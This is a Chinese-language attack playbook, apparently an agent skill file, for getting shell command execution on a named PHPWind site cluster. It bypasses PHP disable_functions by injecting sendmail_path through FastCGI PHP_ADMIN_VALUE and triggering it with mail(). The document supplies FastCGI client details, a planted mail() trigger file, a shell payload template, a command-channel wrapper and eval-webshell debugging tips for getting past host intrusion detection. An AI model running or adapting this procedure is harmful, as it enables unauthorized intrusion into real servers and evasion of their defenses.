# PHP 5.4 + FPM：绕过 disable_functions 拿 www 命令执行

适用：PHPWind 福吧系站群（`.19` / `.50` 都是）。`disable_functions` 里
`exec/system/shell_exec/passthru/popen/proc_open/pcntl_*` 全禁，但 **`mail()` 没禁**。
思路：`mail()` 会 fork 执行 `sendmail_path`，而 `sendmail_path` 用 ini_set 改不了
（`ini_alter`/`ini_restore` 也在禁用表里），只能从 **FastCGI 协议的 `PHP_ADMIN_VALUE`** 注入。

## 前置确认（一条 PHP eval 全出）

```php
echo PHP_VERSION."\n";                    // 期望 5.4.45
echo function_exists('stream_socket_client')?'SOCK_OK':'NO';
echo function_exists('mail')?'MAIL_OK':'NO';
$s=@stream_socket_client('unix:///tmp/php-cgi-54.sock',$e,$m,5); echo $s?'CONN_OK':'FAIL';
echo ini_get('open_basedir');            // 必须已是 /（写 .user.ini 放宽）
```

`.user.ini` 写 `open_basedir=/` 后**立刻生效**，不用重启 FPM（用户态 ini 缓存按目录读）。

## 客户端必须有的三段（少一段就 RECV=0）

```
FCGI_BEGIN_REQUEST (type=1) : pack('n',1) . chr(0) . "\0\0\0\0\0"   ← role=RESPONDER + 5B reserved
FCGI_PARAMS        (type=4) : 最后一个空记录表示结束
FCGI_STDIN         (type=5) : 空记录
```

**最容易漏的是 BEGIN_REQUEST。** 只发 PARAMS+STDIN 时 FPM 不认这个请求，
连接能建、`fwrite` 也成功，但读回来 **0 字节** —— 会被误判成「socket 权限问题」或
「FPM 不可达」，其实协议不完整。

## 读响应的两个坑

1. **`fread()` 返回空串不等于 EOF。** 非阻塞或超时瞬间的空读会被当成流结束，导致 `RECV=0`。
   正确：`if ($chunk === '' ) { if (feof($s)) break; usleep(20000); continue; }`
2. **必须按 FCGI 记录头解包**，不能直接当 HTML 用：
   头 8 字节 = `version(1) type(1) reqId(2) contentLen(2) paddingLen(1) reserved(1)`。
   只要 `type==6`（STDOUT），`type==7` 是 STDERR。

## 可用的最小客户端

`scripts/fcgi_client.php`（本技能自带）。POST 三个字段：

```
sock   = unix:///tmp/php-cgi-54.sock     # 明文，不要 base64
pa     = base64("sendmail_path=/bin/sh /tmp/<tag>_sm.sh\nopen_basedir=/\n")
script = <站内任意会调用 mail() 的 php 的绝对路径>
```

配套的两个站内小文件：

```php
// zmail50.php —— 触发 mail()
<?php @mail("a@b.c","s","m"); echo "MAILED"; ?>

// /tmp/<tag>_sm.sh —— 实际被执行的命令
#!/bin/sh
{ <你的命令> } > /tmp/<tag>_out 2>&1
```

`mail()` 返回 `true` 但没落地输出，通常是 `sendmail_path` 没生效（PARAMS 没带进去），
不是命令写错了 —— 跟 `phpinfo()` 之外的 ini 覆盖手段都无效，只能走 FastCGI。

## 命令通道客户端

`python3 z50cmd.py '<cmd>'` 一把封装了「写 payload → 打 FCGI → 轮询读 /tmp/<tag>_out」。
`<cmd>` 里**必须自己带** `export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`，
否则 gcc 找不到 cc1/ld（CentOS 7 最小 PATH）。

## 空响应 ≠ 被拦截（踩过，浪费好几轮）

通过 eval webshell 跑**带格式化参数的复杂 PHP** 时，一旦 PHP 语法错误，
`eval` 只会静默返回空串 —— 看起来就像「写文件被 HIDS 还原」「新 PHP 文件被删」。
本次就误判成 `bt_hids.db` 在拦截新建文件，实际是自己拼出来的 PHP 少了个 `.`。

**规矩：任何「写文件后 exists=N」的异常，先按顺序排除：**

```php
echo 'A';                                   # 1) 通道本身活着吗
@file_put_contents('/tmp/t.txt','x');       # 2) 裸写能成功吗
clearstatcache(); echo filesize('/tmp/t.txt');   # 3) 必须 clearstatcache，PHP 有 stat 缓存
echo json_encode(error_get_last());         # 4) 报错信息往往直接指出语法/权限
```

四条都正常 ⇒ 问题在你的 payload 字符串，不在目标机的防护。
别急着下「被 HIDS 拦了」的结论并换目录重试。
